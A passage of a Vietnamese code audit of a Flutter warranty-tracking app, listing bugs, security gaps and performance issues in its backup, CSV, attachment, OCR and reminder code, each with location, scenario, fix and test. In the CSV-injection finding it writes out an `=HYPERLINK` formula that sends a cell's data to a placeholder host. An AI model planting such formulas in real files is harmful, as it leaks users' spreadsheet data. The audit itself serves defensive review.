- Cách sửa: `_inspect` yêu cầu `path == 'files/$id'`; lưu `'sha256': stored.sha256 ?? session.usableFiles[id]`.
- Cách test: backup có manifest path trỏ sang entry khác → file vào `corruptedFiles`.
- Effort: S

#### BAK-07 — Backup trùng ID hoặc sai kiểu bị báo "lỗi không rõ" và gợi ý "thử lại" vô ích
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/backup/application/backup_reader.dart:219-226` (cast ngoài `try`); `restore_service.dart:106-124`, `:147-152`; `restore_wizard_controller.dart:211-215`
```dart
final id = a['id'] as String;              // ngoài try → TypeError → UnknownFailure
await db.into(db.items).insert(r);          // id trùng trong backup → SqliteException
```
- Kịch bản lỗi: backup có 2 item/reminder/attachment cùng id (dedupe chỉ so với dữ liệu local) → vi phạm PK → `UnknownFailure` → `RestoreRecovery.retry` → nhập lại mật khẩu, lỗi y hệt. Transaction rollback nên không mất dữ liệu, chỉ sai thông báo.
- Cách sửa: dedupe theo id trong chính backup ở `_plan`; đưa vòng attachments của `_inspect` vào `try` để ném `_Rejected(corrupted)`; map `SqliteException` constraint → `RestoreError.corrupted`.
- Cách test: backup 2 item cùng id → thành công (bỏ bản lặp) hoặc `RestoreRecovery.chooseOther`.
- Effort: S

#### CSV-02 — Chống CSV injection chưa đủ: cột `id`, `currency` không được guard; không xét tab/CR ở đầu
- Severity: Low · Category: Security · Confidence: Confirmed cho id/currency; Suspected cho tab/CR (cần kiểm Excel/LibreOffice có đánh giá `\t=...` không)
- Vị trí: `lib/features/csv/domain/csv_exporter.dart:60`, `:71`; `lib/features/csv/domain/csv_fields.dart:26-31`
```dart
CsvField.id => item.id,
CsvField.currency => price?.currency ?? '',
final _formulaLead = RegExp(r"^'*[=+\-@]");
```
- Kịch bản lỗi: CSV import validate id/currency nhưng restore thì không (BAK-02) → backup độc có `id = '=HYPERLINK("https://x/?"&B2,"x")'` → user export CSV, mở Excel → công thức chạy. `name` bắt đầu `\t=`/`\r=` từ restore cũng lọt.
- Cách sửa: guard mọi cột chuỗi (`text(item.id)`, `text(price?.currency)`); regex `^['\t\r]*[=+\-@\t\r]`. Sửa gốc là BAK-02.
- Cách test: `CsvExporter.export` với `id: '=1+1'`, `name: '\t=1+1'` → có tiền tố `'`.
- Effort: S

#### CSV-03 — Dedupe theo `id` khi import CSV phân biệt hoa thường
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/csv/application/csv_import_service.dart:40-43`, `:162`, `:192`
```dart
final _uuid = RegExp(r'^[0-9a-f]{8}-...$', caseSensitive: false);
final usable = id != null && _uuid.hasMatch(id) ? id : null;
```
- Kịch bản lỗi: file có UUID viết hoa → `knownIds` (chữ thường) không khớp → item bị nhân đôi với PK viết hoa, lệch quy tắc "trùng id → bỏ qua".
- Cách sửa: `? id.toLowerCase() : null`.
- Cách test: DB có id `abc…`, import `ABC…` → `duplicates == 1`.
- Effort: S

#### CSV-04 — CSV chỉ đọc UTF-8: file UTF-16 (BOM) hoặc ANSI bị biến dạng không cảnh báo
- Severity: Low · Category: Bug (lệch §6.7) · Confidence: Confirmed
- Vị trí: `lib/features/csv/domain/csv_header_map.dart:333-334`
```dart
var text = utf8.decode(bytes, allowMalformed: true);
if (text.startsWith('﻿')) text = text.substring(1);
```
- Kịch bản lỗi: file `FF FE …` (Excel "Unicode Text") → header rác, mapping thất bại. CSV cp1252/cp1258 → chữ có dấu thành `U+FFFD`, tên tiếng Việt/Đức nhập hỏng.
- Cách sửa: nhận BOM `FF FE`/`FE FF` → decode UTF-16; nếu `utf8.decode` (không `allowMalformed`) ném lỗi → fallback `latin1` + cảnh báo encoding.
- Cách test: fixture UTF-16LE và cp1252.
- Effort: S

#### CSV-05 — `_parseMinor` của CSV tràn số nguyên âm thầm
- Severity: Low · Category: Bug · Confidence: Confirmed (cùng nhóm ATT-05, nên sửa chung)
- Vị trí: `lib/features/csv/domain/csv_row_parser.dart:199-207`
```dart
final wholeValue = whole.isEmpty ? 0 : int.tryParse(whole);
var minor = wholeValue * scale;
```
- Kịch bản lỗi: `184467440737095516` × 100 tràn 64-bit thành số dương nhỏ → giá sai được nhập, không báo `priceUnreadable`.
- Cách sửa: `if (whole.length > 15) return null;`
- Cách test: `parseCsvRow` với price `184467440737095516` → `CsvRowError.priceUnreadable`.
- Effort: S

> Ghi chú trùng lặp: bản rõ CSV export (`cache/share_plus`), CSV import và bản sao `.swbackup` (tới 2 GB, dễ gây ENOSPC khi restore) trong `cache/file_picker` cùng gốc với ATT-01/RPT-03 — sửa chung bằng cách thêm hai thư mục vào `TempDirs` và gọi `FilePicker.clearTemporaryFiles()` sau khi đọc xong.

**Điểm tốt đã xác nhận (module 3.2):** AES-256-GCM theo frame (nonce = prefix ngẫu nhiên 8 B + counter, AAD gồm header/counter/len), bắt buộc end frame, chặn dữ liệu sau end frame; salt 16 B từ `Random.secure()`, PBKDF2 600k vòng, header chặn `rounds == 0 || > 10M` và `len > 1 MiB`; MAC kiểm trước khi trả plaintext, sai frame 0 báo WrongPassword; backup/restore stream trong worker có backpressure (`BackupAck`); restore merge trong một `db.transaction`, file attachment xóa nếu transaction lỗi; ZIP giải mã nằm trong `cache/restore`, xóa ở `finally`/`dispose`/khởi động; không giải nén ra đĩa nên zip-slip trong tên entry không tác động filesystem (trừ BAK-01); settings restore chỉ nhận whitelist `backupSettingKeys`; field thiết bị (`serialEnc`, `serialHash`, `blobPath`, `thumbPath`) loại khỏi backup và tính lại khi restore; restore bị chặn khi `openFailure`; kiểm `formatVersion`/`schemaVersion`; CSV import có trần 5 MB, id UUID, currency `^[A-Z]{3}$`, `validateItem` mỗi dòng, dry run trước khi ghi; CSV export UTF-8 BOM, RFC 4180, guard `= + - @` cho cột text; `PopScope` chặn back khi đang restore, guard bấm nhiều lần, `ref.mounted` sau mọi await.

### 3.3 Module: Items, Attachments, Scan

#### ATT-01 — Bản rõ ảnh/PDF (còn EXIF/GPS) nằm lại trong `cacheDir`, ngoài phạm vi dọn của `TempDirs`
- Severity: High · Category: Security · Confidence: Confirmed (đã tự đọc lại `system_attachment_picker.dart` và `temp_dirs.dart`; hành vi plugin theo mã nguồn pub cache)
- Vị trí: `lib/features/attachments/data/system_attachment_picker.dart:18-44`, `:70-83`; `lib/features/attachments/providers.dart:137-145`; `lib/features/scan/data/mlkit_ocr_gateway.dart:18-23`; `lib/core/files/temp_dirs.dart:9-23`
```dart
final file = await _images.pickImage(source: camera ? ImageSource.camera : ImageSource.gallery);
...
return Ok(PickedInput(name: name, bytes: await read(), source: origin)); // file nguồn không bị xóa
// TempDirs.all => [attachmentCache, exports, backups, restore]
```
- Kịch bản lỗi: camera — `image_picker_android` ghi ảnh full-res (còn EXIF/GPS) vào `getCacheDir()/<uuid>.jpg`; gallery — plugin chép vào `cacheDir/<uuid>/<name>`; PDF — `android_file_picker` chép vào `cacheDir/file_picker/<uuid>/<name>`; share — `share_plus` chép bản giải mã vào `cache/share_plus/` (chỉ xóa ở lần share sau); OCR — file `ocr_*` còn lại khi process bị kill. App không xóa file nào trong số này. Mọi hóa đơn/ảnh đã chụp hoặc chọn đều có bản rõ không mã hóa → vô hiệu mã hóa per-file trước root/forensic (mối đe dọa c) và trái §6.1 "TempDirs gom mọi thư mục chứa bản rõ". Liên quan RPT-03 (PDF/CSV đã share).
- Đã kiểm tra nơi khác: `bootstrap.dart:215` và `background_task.dart:55` chỉ dọn 4 thư mục của `TempDirs`; không có `FilePicker.clearTemporaryFiles` hay xóa path của `XFile`.
- Cách sửa: xóa file nguồn ngay sau khi đọc; thêm `share_plus`, `file_picker` vào `TempDirs` (dọn khi khởi động + job hằng ngày với điều kiện >1 h).
```dart
try { return Ok(PickedInput(name: name, bytes: await read(), source: origin)); }
finally { await File(path).delete().catchError((_) => File(path)); } // thêm tham số path
// TempDirs: Directory(p.join(tmp.path, 'share_plus')), Directory(p.join(tmp.path, 'file_picker'))
```
- Cách test: thiết bị dev: chụp/chọn ảnh/PDF rồi share, `adb shell run-as com.xocami.smart_warranty.dev ls -R cache` → không còn `.jpg`/`.pdf` ngoài `attachment_cache`. Unit test `_read` với fake trả path → file bị xóa.
- Effort: S

#### ATT-02 — Xem PDF nhiều trang: native raster toàn bộ trang dồn vào `StreamController` không backpressure → OOM
- Severity: High · Category: Performance / Potential Bug · Confidence: Confirmed theo đường code (tự kiểm: `printing-5.15.1/lib/src/method_channel.dart:292` tạo `StreamController<PdfRaster>()` không `onPause`; `PrintingJob.java:449` lặp `for (int i = 0; i < pageCount; i++)`). Ngưỡng crash cần đo với PDF 200–500 trang.
- Vị trí: `lib/features/attachments/presentation/attachment_pages.dart:182-198`, `:223-229`; `lib/core/files/printing_pdf_rasterizer.dart:37-47`
```dart
await for (final page in Printing.raster(pdf, dpi: _viewerDpi)) { yield ...; if (++count > limit) return; }
...
if (ahead >= _lookahead && !sub.isPaused) sub.pause();
```
- Kịch bản lỗi: mở manual PDF 300 trang (≤25 MB). Native render mọi trang, không cancel/backpressure. Mỗi trang A4 144 dpi RGBA ≈ 8 MB. Viewer pause sau 4 trang nhưng event vẫn bị buffer → ~2,4 GB → LMK/OOM kill. Đóng viewer không dừng native, CPU vẫn render hết. `limit` = 100 chỉ có tác dụng khi đã cuộn tới trang 101.
- Cách sửa: raster theo yêu cầu, mỗi lần một trang bằng `Printing.raster(pdf, pages: [i])`, dừng khi stream rỗng.
```dart
Stream<PdfPageImage> pages(Uint8List pdf, {required int limit}) async* {
  for (var i = 0; i < limit; i++) {
    final p = await page(pdf, index: i).catchError((_) => null);
    if (p == null) return;
    yield p;
  }
}
```
- Cách test: integration test trên thiết bị với PDF 300 trang, theo dõi `dumpsys meminfo` khi mở viewer rồi đóng ngay. Widget test với fake rasterizer đếm số trang được yêu cầu khi đang pause.
- Effort: M

#### ATT-03 — Lưu form: thêm tệp chạy trước xóa tệp → user Free mất ảnh vừa thêm
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/attachments/application/attachment_use_cases.dart:208-221` (so với `attachment_strip.dart:89-94`, `lib/features/entitlements/providers.dart:32-43`)
```dart
for (final s in add) { if (await _commit(itemId, s) is Err) failed++; }
for (final id in removeIds) { if (await _delete(id) is Err) failed++; }
```
- Kịch bản lỗi: Free, item có 1 hóa đơn + 3 ảnh. Trong form sửa bỏ 1 ảnh, thêm 1 ảnh mới. Gate UI tính cả `removedIds` nên cho thêm; khi `apply`, `CommitStagedAttachment.limitCheck` đọc DB (vẫn 3 ảnh) → Blocked → ảnh staged bị xóa vĩnh viễn, snackbar "1 tệp không đính kèm được".
- Cách sửa: chạy vòng `removeIds` trước vòng `add`.
- Cách test: unit test `ApplyAttachmentChanges` với fake repo + limit check thật (Free, 1 receipt + 3 photo): remove 1, add 1 → 0 lỗi.
- Effort: S

#### ATT-04 — Luồng Scan ghi đè rồi xóa bản nháp "Thêm đồ" đang có mà không hỏi
- Severity: Medium · Category: Potential Bug (mất dữ liệu) · Confidence: Confirmed
- Vị trí: `lib/features/scan/application/scan_review_controller.dart:73-78`, `:126`; `lib/features/items/application/item_form_controller.dart:52`, `:60-64`; `lib/features/items/presentation/item_form_page.dart:347-349`
```dart
ref.onDispose(() => drafts.clear('new'));   // review page
_form.update((v) => _fill(v, merge));        // ghi draft key 'new' sau 1 s
if (widget.fromScan) return;                 // form từ scan không offer draft
```
- Kịch bản lỗi: user đang nhập tay đồ mới, app bị kill → draft `draft_item_new` lưu (UI_UX §325 hứa khôi phục). Lần sau mở Quick Add → Scan: review form dùng cùng key `new`, OCR điền xong ghi đè draft cũ, rời trang `clear('new')` → draft cũ mất, không có prompt.
- Cách sửa: key draft riêng cho scan (`base?.id ?? (fromScan ? 'scan' : 'new')`) truyền qua `ItemFormArgs`; hoặc hỏi trước khi scan nếu đã có draft `new`.
- Cách test: unit test với fake draft store: lưu draft `new`, build + dispose `ScanReviewController` → draft `new` vẫn còn.
- Effort: S

#### ATT-05 — Giá: `parseMinor` ném `UnsupportedError` với Infinity; giá không có trần nên `SUM` tràn số
- Severity: Medium · Category: Bug · Confidence: Confirmed (agent đã chạy thử `NumberFormat.parse` trên Dart VM; `SUM` integer overflow theo tài liệu SQLite)
- Vị trí: `lib/core/utils/money_format.dart:28-37`; `lib/core/widgets/form_widgets.dart` (~241, `MoneyField`); `lib/features/items/domain/item_validation.dart:57-63`; `lib/features/items/data/drift_item_repository.dart:247-256`; `lib/features/scan/domain/receipt_text.dart:185-189`; `lib/features/reports/data/drift_report_repository.dart:32-43`
```dart
final value = NumberFormat.decimalPattern(locale).parse(trimmed);
return (value * pow(10, currencyDigits[currency] ?? 2)).round(); // chỉ catch FormatException
```
- Kịch bản lỗi:
  - (a) Dán 310 chữ số vào ô giá (formatter chỉ lọc `[0-9.,-]`, không `maxLength`) → `parse` trả `Infinity` → `.round()` ném `UnsupportedError` từ `build()` (qua `visibleErrors` → `errorsOf`), `_writeDraft`/`toJson`, `_blurPrice` → form thành error widget.
  - (b) Nhập `99999999999999999999` USD → clamp về `9223372036854775807`, vẫn lưu được (validation chỉ chặn số âm). Thêm item USD bất kỳ → `SUM(price_minor)` ném "integer overflow" → khối tổng quan Home biến mất, tab Reports kẹt ở ErrorState (Retry lỗi lại), `_summaryLines` của PDF tràn int âm thầm.
  - (c) OCR "TOTAL 99999999999999999" → `parseAmountMinor` lấy `whole * 100` bị wrap 64-bit → đề xuất giá rác/âm.
- Cách sửa: `parseMinor` trả null nếu `!value.isFinite || value.abs() > 1e15`; thêm `ItemError.priceTooLarge` (vd. minor ≤ 10^15) cho form và CSV import; `parseAmountMinor` từ chối `intPart.length > 15`; hoặc dùng `TOTAL()` thay `SUM()`. §5.1 chỉ có "Price ≥ 0": Suspected – cần quyết định mức trần.
- Cách test: `parseMinor('9' * 400, 'USD', 'en') == null`; validation với giá 10^16 → lỗi; repo test 2 item giá lớn → `watchSummary`/report không ném.
- Effort: S

#### ATT-06 — Trang chi tiết watch toàn bộ inventory; mỗi lần stream phát lại giải mã mọi item trên main isolate
- Severity: Medium · Category: Performance · Confidence: Code Confirmed; mức jank Suspected (cần profile ~1000 item)
- Vị trí: `lib/features/items/presentation/item_detail_page.dart:100-112`; `lib/features/items/data/drift_item_repository.dart:163-169`, `:349-353`, `:514-522`; `lib/features/settings/presentation/premium_section.dart:31`
```dart
final items = ref.watch(itemsProvider);   // watchAll()
list.where((i) => i.id == widget.itemId).firstOrNull
...
return [for (final row in rows) await _toItemLenient(row, service)]; // 3 AES-GCM/row
```
- Kịch bản lỗi: mở một item → giải mã serial, invoice, notes của mọi item (`cryptography` pure Dart, main isolate). Mỗi lần ghi bảng `items` (toggle reminder, lưu, khôi phục) giải mã lại toàn bộ. Home (`watchList`, sống mãi trong `StatefulShellRoute`) cũng vậy dù không hiển thị serial/notes. Settings `PremiumSection` watch `itemsProvider` chỉ để đếm (kể cả khi Premium, giá trị không dùng) → sau lần đầu mở Settings, mỗi thay đổi item giải mã thêm một lượt toàn bộ (1.000 item ≈ 3.000 lần giải mã/lần sửa). Lệch §10 "phân trang/stream theo filter".
- Cách sửa: `watchOne(id)` (`watchSingleOrNull`) cho trang chi tiết; list dùng mapper không giải mã field nhạy cảm (giải mã lười khi mở chi tiết); Settings dùng `final used = premium ? null : ref.watch(summaryProvider).value?.total;` (đã có `total` tính bằng SQL ở `home_query.dart:167`).
- Cách test: benchmark repo 1000 row có notes, đo `_toItems`; DevTools timeline khi toggle reminder ở trang chi tiết; fake repo đếm số lần `watchAll` khi mở Settings với Premium → 0.
- Effort: M

#### ATT-07 — OCR đọc ảnh gốc không qua giới hạn kích thước; ảnh 108 MP hợp lệ bị báo "hỏng"
- Severity: Medium · Category: Potential Bug · Confidence: Phần từ chối ảnh Confirmed; phần OOM ở ML Kit Suspected (thử PNG 20000×20000 ~1 MB qua Quick Add)
- Vị trí: `lib/features/scan/application/ocr_service.dart:57-70`; `lib/features/scan/data/mlkit_ocr_gateway.dart:23-27`; `lib/core/files/attachment_processor.dart:14`, `:104-108`; `lib/features/attachments/data/system_attachment_picker.dart:23-25`
```dart
final image = isPdf(input.bytes) ? await rasterizer.firstPage(...) : input.bytes; // raw
...
if (decoder == null || info == null || info.width * info.height > _maxPixels) throw const _CorruptImage();
```
- Kịch bản lỗi: (a) ảnh 108 MP từ gallery (15–25 MB) bị `AttachmentProcessor` ném `_CorruptImage` → "tệp hỏng" với ảnh hợp lệ. (b) Cùng ảnh đó hoặc PNG bomb đi thẳng vào `InputImage.fromFilePath`; converter của `google_mlkit_commons` chỉ `catch IOException` → OOM khi decode bitmap có thể crash.
- Cách sửa: `pickImage(maxWidth: 4000, maxHeight: 4000, imageQuality: 90)` (native resize, plugin tự xóa file gốc khi scale); `OcrService` bỏ qua ảnh có số pixel > `_maxPixels`.
- Cách test: unit test processor với JPEG header 12000×9000; thử thủ công PNG bomb ở luồng Scan.
- Effort: S

#### ATT-08 — Thumbnail: không có LRU bytes như thiết kế; mỗi card mở một Drift stream và giải mã trên main isolate
- Severity: Low · Category: Performance · Confidence: Confirmed (lệch §10); tác động Suspected
- Vị trí: `lib/features/items/presentation/home_page.dart:131-143`; `lib/features/attachments/providers.dart:123-135`; `lib/core/files/attachment_store.dart:101-108`
```dart
ref.watch(itemAttachmentsProvider(item.id))        // 1 stream/card
ref.watch(attachmentThumbnailProvider(photo.id))   // autoDispose, decrypt main isolate
```
- Kịch bản lỗi: cuộn nhanh danh sách dài → mỗi card tạo một query stream (chạy lại mỗi khi bảng attachments đổi) và giải mã AES pure-Dart ~20–30 KB trên UI thread; cuộn ngược giải mã lại vì `autoDispose`.
- Cách sửa: query gộp "ảnh đại diện theo item" cho Home; LRU ~200 entry cho bytes thumbnail hoặc `ref.keepAlive()` có timer.
- Cách test: DevTools frame chart khi fling 500 item có ảnh.
- Effort: M

#### ATT-09 — Barcode từ camera không giới hạn độ dài, không lọc ký tự điều khiển
- Severity: Low · Category: Potential Bug · Confidence: Confirmed
- Vị trí: `lib/features/scan/presentation/code_scan_page.dart:61-69`; `lib/features/scan/data/mobile_camera_view.dart:37-44`; `lib/features/scan/domain/serial_from_code.dart:1-12`
```dart
final trimmed = code.trim();
... context.pop(trimmed);   // dialog nhập tay có maxLength 64, camera thì không
```
- Kịch bản lỗi: QR 2 KB hoặc GS1 DataMatrix chứa `\x1D` (FNC1) vào nguyên ô barcode → `barcodeTooLong` hoặc ký tự lạ; `serialFromCode` có thể đề xuất serial chứa `\x1D` (nhánh `_labelled` `\S+` không có trần); ký tự bidi U+202E đảo hướng hiển thị.
- Cách sửa: trong `_onCode` bỏ `\p{Cc}`/`\p{Cf}`, cắt về `_maxCodeLength` (hoặc từ chối kèm snackbar); trần 64 trong `serialFromCode`.
- Cách test: `serialFromCode('SN:' + 'A' * 100) == null`; widget test `_onCode('\u001dABC‮')`.
- Effort: S

#### ATT-10 — Camera trong dải đính kèm bỏ qua `CameraPermissionGate`
- Severity: Low · Category: Potential Bug · Confidence: Suspected (cần kiểm `attachmentErrorText` của `UnknownFailure('camera_access_denied')` trên thiết bị)
- Vị trí: `lib/features/attachments/presentation/attachment_strip.dart:383-391`; `application/attachment_strip_controller.dart:48-56`; `application/item_attachment_adder.dart:29-38`
```dart
(AppIcons.camera, l.attachSourceCamera, PickSource.camera),  // không qua chooseCaptureSource
```
- Kịch bản lỗi: quyền camera bị chặn vĩnh viễn ("Don't ask again") → `image_picker` từ chối ngay → `UnknownFailure` → snackbar lỗi chung, không có đường mở Settings (luồng Scan thì có màn `blocked`).
- Cách sửa: khi `source == camera` đi qua `chooseCaptureSource` (hoặc `gate.check()` rồi `showCameraPrimer(blocked)`).
- Cách test: widget test với fake gateway trả `permanentlyDenied` → hiện primer blocked.
- Effort: S

#### ATT-11 — Đổi loại tệp ở viewer bỏ qua giới hạn Free
- Severity: Low · Category: Security (bypass premium, mức (d)) · Confidence: Confirmed
- Vị trí: `lib/features/attachments/presentation/attachment_viewer_page.dart:308-334`; `application/attachment_use_cases.dart:242-249`
```dart
Future<Result<Attachment>> call(String id, AttachmentKind kind) => _repo.changeKind(id, kind);
```
- Kịch bản lỗi: Free có 1 hóa đơn + 3 ảnh → đổi hóa đơn thành ảnh → thêm hóa đơn mới ("hóa đơn đầu miễn phí") → lặp lại, số tệp không giới hạn.
- Cách sửa: chặn đổi hóa đơn duy nhất sang loại khác khi item Free đã đủ 3 tệp được tính (dùng `checkAttach`).
- Cách test: unit test use case với entitlement Free.
- Effort: S

#### ATT-12 — Serial copy vào clipboard không đánh dấu nhạy cảm, không tự xóa
- Severity: Low · Category: Security · Confidence: Confirmed
- Vị trí: `lib/features/items/presentation/item_serial_row.dart:20-27`
```dart
await Clipboard.setData(ClipboardData(text: widget.serial));
```
- Kịch bản lỗi: serial đã che trong UI (`maskSerial`) nhưng sau khi copy nằm vô thời hạn trong clipboard; Android 13+ hiện preview; IME/app khác đọc được.
- Cách sửa: thêm method vào channel native đặt `ClipDescription.EXTRA_IS_SENSITIVE`; tối thiểu xóa clipboard sau 60 s nếu nội dung vẫn là serial.
- Cách test: thủ công trên Android 13 → preview bị ẩn.
- Effort: S

#### ATT-13 — Tệp ≥10 MB: giải mã ra đĩa rồi vẫn đọc toàn bộ vào RAM
- Severity: Low · Category: Security / Performance · Confidence: Confirmed
- Vị trí: `lib/features/attachments/application/attachment_use_cases.dart:320-336`; `lib/features/attachments/providers.dart:161-169`
```dart
Ok(value: CachedFileContent(:final file)) => await file.readAsBytes(),
```
- Kịch bản lỗi: mục tiêu §6.1 (không giữ file lớn trong RAM) không đạt; mỗi lần xem tệp lớn lại tạo thêm một bản rõ trên đĩa mà không có lợi gì; `printing` còn chép thêm một bản qua channel.
- Cách sửa: viewer luôn dùng `readBytes` (đã chạy trong isolate); bỏ nhánh `readToCache` trừ khi có consumer thật sự cần file.
- Cách test: unit test `attachmentBytesProvider` với attachment 12 MB → không có file trong `attachment_cache`.
- Effort: S

#### ATT-14 — Parse hóa đơn chạy trên main isolate, compile RegExp mỗi dòng
- Severity: Low · Category: Performance · Confidence: Code Confirmed (lệch §10 "OCR post-processing chạy trong Isolate.run"); tác động Suspected
- Vị trí: `lib/features/scan/domain/receipt_dates.dart:48-82`; `lib/features/scan/application/ocr_service.dart:62-79`
```dart
final dayMonth = RegExp(r'(?<!\d)(\d{1,2})...' + conn + ..., unicode: true); // trong _datesIn, mỗi dòng
```
- Kịch bản lỗi: hóa đơn siêu thị ~200 dòng → vài trăm lần compile RegExp + `findWord` lồng nhau → jank khi chuyển phase; `timeout(10s)` không ngắt được code đồng bộ.
- Cách sửa: tạo sẵn RegExp trong `ReceiptRules`; chạy `parser.parse` trong `Isolate.run`.
- Cách test: benchmark `ReceiptParser.parse` với fixture 300 dòng.
- Effort: S

**Điểm tốt đã xác nhận (module 3.3):** ảnh resize ≤1600 px, xóa EXIF/GPS, mã hóa lại JPEG trong `Isolate.run`, guard 50 MP và 25 MB (kiểm `size` trước khi đọc); nhận dạng ảnh/PDF bằng magic bytes, đường dẫn lưu `attachments/<uuid>.enc` nên không path traversal; mã hóa/giải mã attachment trong worker isolate, ghi `.tmp` + rename + `syncDirectory`, kiểm ổ đầy, map ENOSPC/SQLITE_FULL; staging dọn trên mọi nhánh lỗi, `sweepOrphans` (grace 1 h), purge xóa file sau khi DB commit; AAD gắn `table:column:rowId`, draft form mã hóa, `serial_hash` HMAC để tìm kiếm; serial che, text chia sẻ bỏ serial/số hóa đơn/ghi chú; barcode không bao giờ mở như URL, LIKE escape `\ % _`; chống double-tap (`SubmitBusy`, `_finishing`, `_once`...), check `mounted`; `rev` + kiểm stale revision; soft delete/restore đồng bộ reminder trong cùng transaction; khôi phục ảnh camera khi process bị kill (`retrieveLostData`).

### 3.4 Module: Reminders, Warranty, Notifications

#### REM-01 — Hoàn tác sau "Xong"/"Hoãn" ở tab Nhắc nhở không bao giờ có tác dụng
- Severity: High · Category: Bug · Confidence: Confirmed (đã đọc lại code khi tự kiểm chứng)
- Vị trí: `lib/features/reminders/application/reminder_controller.dart:89-96` (cùng `:47-87`); `lib/features/reminders/data/reminder_rows.dart:23`, `:54`; `lib/core/providers.dart:70`
```dart
Future<void> undo(ReminderUndo undo) async {
  final stored = await _store.find(undo.previous.id);
  if (stored?.reminder.updatedAt != undo.writtenAt) return;
// reminder_rows.dart
DateTime ms(int v) => DateTime.fromMillisecondsSinceEpoch(v, isUtc: true);
```
- Kịch bản lỗi: `writtenAt` = `DateTime.now()` (local, độ chính xác micro giây). `updatedAt` ghi xuống DB dạng `millisecondsSinceEpoch` rồi đọc lại thành `DateTime` UTC. `DateTime ==` yêu cầu cùng instant **và** cùng `isUtc`, nên so sánh luôn khác và `undo` luôn `return` sớm. Người dùng lỡ vuốt "Xong" thẻ "Máy giặt – còn 7 ngày", bấm "Hoàn tác" → snackbar biến mất nhưng reminder vẫn DONE. Tab Xong không cho thao tác (`actionable: false`) nên không mở lại được. Với reminder lặp, bản kế tiếp đã tạo cũng không bị xóa.
- Tự kiểm chứng: `reminder_actions.dart:23,70,91,107` đều đặt `updatedAt: now`; `_clock` = `clockProvider` = `DateTime.now`. Test pass vì `FakeReminderStore` giữ nguyên object `DateTime`, không qua Drift. Undo của "Xóa" (`restore`) không bị lỗi này.
- Cách sửa:
```dart
if (stored?.reminder.updatedAt.millisecondsSinceEpoch !=
    undo.writtenAt.millisecondsSinceEpoch) return;
```
- Cách test: test với Drift in-memory + `DriftReminderStore` thật, clock `() => DateTime(2026,6,15,9,0,0,0,123)`: `markDone` → `undo` → status OPEN; tương tự với `snooze`.
- Effort: S

#### REM-02 — Scheduler gỡ notification vừa hiện trên khay (và hủy alarm inexact đang bị Doze hoãn) khi giờ hẹn vừa qua
- Severity: High · Category: Bug · Confidence: Confirmed với notification đã hiện; Suspected với alarm bị Doze hoãn (kiểm bằng `adb shell dumpsys deviceidle force-idle`)
- Vị trí: `lib/features/reminders/application/notification_scheduler.dart:67-73`; `lib/features/reminders/domain/notification_plan.dart:97-98`; `lib/features/reminders/data/local_notification_gateway.dart:157-160`
```dart
if (fireAt.isAfter(now)) due.add(...);            // notification_plan.dart
for (final id in {...known.keys, ...pending}) {   // notification_scheduler.dart
  if (!wanted.containsKey(id)) await gateway.cancel(id);
}
```
- Kịch bản lỗi: 09:00 notification "Máy giặt còn 7 ngày" hiện; ledger vẫn giữ id. 09:30 job workmanager chạy (hoặc app resume, hoặc người dùng lưu đồ khác) → `fireAt <= now` nên id không còn trong `wanted` → `cancel(id)`. `FlutterLocalNotificationsPlugin.cancel` (23.0.4) gọi cả `alarmManager.cancel` lẫn `notificationManager.cancel(id)` → notification biến mất khỏi khay trước khi người dùng kịp thấy. Với `inexactAllowWhileIdle`, alarm 09:00 có thể bị Doze hoãn; scheduler chạy trước khi alarm bắn sẽ hủy hẳn. §6.3.2 chỉ nói hủy notification "đã lên lịch không còn nằm trong tập".
- Tự kiểm chứng: đọc lại `run()` — không có ngoại lệ nào cho id đã bắn; vòng cancel lấy cả `known.keys` (ledger) nên id đã hiện chắc chắn bị cancel. Việc gỡ notification sau khi bấm action đã do `AndroidNotificationAction.cancelNotification = true` lo, nên sửa không làm hỏng luồng action.
- Cách sửa: tính tập "còn liên quan" từ đầu ngày, chỉ lên lịch cái ở tương lai.
```dart
final dayStart = DateTime(now.year, now.month, now.day);
final relevant = planNotifications(reminders: open, now: dayStart, ...);
final keepIds = {for (final n in relevant) n.id};
for (final id in {...known.keys, ...pending}) {
  if (!keepIds.contains(id)) await gateway.cancel(id);
}
final planned = relevant.where((n) => n.fireAt.isAfter(now));
```
- Cách test: unit với fake gateway, reminder 09:00: chạy lúc 08:00 rồi 09:30 → `gateway.cancelled` rỗng; đánh DONE rồi chạy lại → bị cancel. Máy thật: đặt reminder trước 2 phút, đợi hiện, mở app → notification vẫn còn.
- Effort: M

#### REM-03 — DB mở lỗi (fallback in-memory) làm hủy toàn bộ notification đã lên lịch
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/bootstrap.dart:81-94`, `:131`, `:155-156`, `:163-172`, `:182-188`
```dart
db = AppDatabase(NativeDatabase.memory());
...
final reminderSync = DriftReminderSync(db, DateTime.now);
final scheduler = buildNotificationScheduler(db, gateway: gateway);
reminderSync.onSynced = scheduler.run;
```
- Kịch bản lỗi: mở DB lỗi (kể cả lỗi tạm thời `SQLITE_BUSY`/`IOERR`/`FULL`/`CANTOPEN`) → app chạy trên DB rỗng trong RAM. Sau frame đầu `syncAll()` → `scheduler.run()`: `openReminders()` rỗng nhưng `pendingIds()` là dữ liệu thật → `cancel` toàn bộ ~50 alarm. Mỗi lần resume lại hủy tiếp, kể cả những gì job hằng ngày vừa lên lịch lại. Dữ liệu có thể còn nguyên nhưng người dùng mất mọi nhắc nhở.
- Đã kiểm tra nơi khác: `openFailureProvider` chỉ chặn ghi/backup/restore/CSV, không chặn scheduler.
- Cách sửa:
```dart
if (dbFailure == null) reminderSync.onSynced = scheduler.run;
// _ResumeObserver và rescheduleNotificationsProvider: no-op khi dbFailure != null
```
- Cách test: tách wiring thành hàm nhận `dbFailure`, test `onSynced == null` và fake gateway không nhận `cancel`. Máy thật: làm hỏng `db.sqlite` qua adb, mở app, `dumpsys alarm` vẫn còn alarm.
- Effort: S

#### REM-04 — "Hoãn 7 ngày" trên reminder chưa tới hạn lại kéo nó về SỚM hơn
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reminders/domain/reminder_actions.dart:88-111`; `lib/features/reminders/domain/reminder_board.dart:77-79`; `lib/features/reminders/presentation/reminders_page.dart:111-112`
```dart
reminder.copyWith(snoozedUntil: today + snoozeDays, ...)  // custom
snoozedUntil: capped ? warrantyEnd : today + snoozeDays,   // warranty
